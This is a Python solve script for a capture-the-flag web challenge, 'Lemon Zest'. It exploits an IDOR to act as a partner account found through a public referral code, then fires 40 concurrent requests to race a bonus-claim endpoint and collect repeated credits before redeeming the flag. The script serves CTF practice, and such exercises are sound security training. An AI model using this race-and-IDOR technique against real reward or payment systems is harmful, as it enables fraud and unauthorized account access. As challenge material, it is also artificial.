#!/usr/bin/env python3
"""
Solve script for Lemon Zest.

Steps:
  1. Register a fresh account.
  2. Recon: read the homepage's "Our Partners" list to get a public
     referral code, then resolve it via /api/referral/<code> to learn
     a partner_id. (The IDOR: nothing stops us from then acting as
     that partner.)
  3. Fire many concurrent POSTs at /api/partner/<partner_id>/bonus-claim
     -- a TOCTOU race lets multiple of them land before the
     already-claimed flag is set, crediting the bonus repeatedly.
  4. Once points >= threshold, redeem the flag.

Usage:
  python3 solve.py [BASE_URL]      # default http://127.0.0.1:5001
"""
import re
import sys
import threading

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5001"
N_WORKERS = 40


def main():
    s = requests.Session()

    username = "solver_" + str(threading.get_ident())
    r = s.post(f"{BASE}/api/register", json={"username": username, "password": "pw"})
    assert r.ok, r.text
    print(f"[+] registered as {username}")

    # --- recon: find a referral code from the public homepage ---
    home = s.get(f"{BASE}/").text
    codes = re.findall(r"referral code:\s*<code>([^<]+)</code>", home)
    assert codes, "no referral codes found on homepage"
    code = codes[0]
    print(f"[+] found public referral code: {code}")

    r = s.get(f"{BASE}/api/referral/{code}")
    assert r.ok, r.text
    partner_id = r.json()["partner_id"]
    print(f"[+] resolved referral code -> partner_id={partner_id} (IDOR target)")

    # --- baseline: confirm welcome bonus is single-shot (not the bug) ---
    r1 = s.post(f"{BASE}/api/welcome-bonus/claim")
    r2 = s.post(f"{BASE}/api/welcome-bonus/claim")
    assert r1.ok and not r2.ok, "welcome bonus should be exactly one-shot"
    print("[+] confirmed welcome-bonus endpoint is properly one-shot (as expected)")

    # --- exploit: race the hidden partner bonus-claim endpoint ---
    results = []
    lock = threading.Lock()

    def worker():
        resp = s.post(f"{BASE}/api/partner/{partner_id}/bonus-claim")
        with lock:
            results.append(resp.status_code)

    threads = [threading.Thread(target=worker) for _ in range(N_WORKERS)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    successes = sum(1 for c in results if c == 200)
    print(f"[+] race fired {N_WORKERS} concurrent requests -> {successes} succeeded "
          f"(expected: more than 1 if the race worked)")

    whoami = s.get(f"{BASE}/api/whoami").json()
    print(f"[+] current points: {whoami['points']}")

    r = s.post(f"{BASE}/api/redeem-flag")
    if r.ok:
        flag = r.json()["flag"]
        print(f"\n[+] FLAG: {flag}")
        return flag
    else:
        print(f"[-] redeem failed: {r.text}")
        return None


if __name__ == "__main__":
    main()
